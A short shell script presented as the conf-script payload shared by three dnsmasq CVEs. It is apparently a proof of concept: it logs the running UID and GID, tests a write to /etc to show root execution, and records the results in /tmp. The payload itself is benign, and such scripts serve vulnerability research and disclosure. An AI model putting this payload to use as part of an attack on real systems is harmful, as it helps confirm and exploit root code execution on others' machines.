#!/bin/sh
# conf-script payload shared by CVE-2026-142342 / -142348 / -142353.
#
# dnsmasq runs conf-script as the user dnsmasq started as.  There is no `id`
# applet in this busybox, so the identity is established by reading /proc/self
# and by writing somewhere only root can write -- a successful write to
# /etc is proof of euid 0, a failure is proof it is not.
P=/tmp/CVE_2026_14234x_PROOF
{
    echo "=== conf-script executed $(date)"
    echo "self-status: $(sed -n 's/^Uid:[[:space:]]*//p' /proc/self/status 2>/dev/null)"
    echo "self-status-gid: $(sed -n 's/^Gid:[[:space:]]*//p' /proc/self/status 2>/dev/null)"
    # /root is 0700 root:root; /etc is root-owned.  Either write is euid 0.
    if echo x > /etc/.cve_14234x_uidtest 2>/dev/null; then
        echo "root-write: YES (/etc written)"
        rm -f /etc/.cve_14234x_uidtest
    else
        echo "root-write: NO"
    fi
    echo "ppid: $PPID"
} >> $P
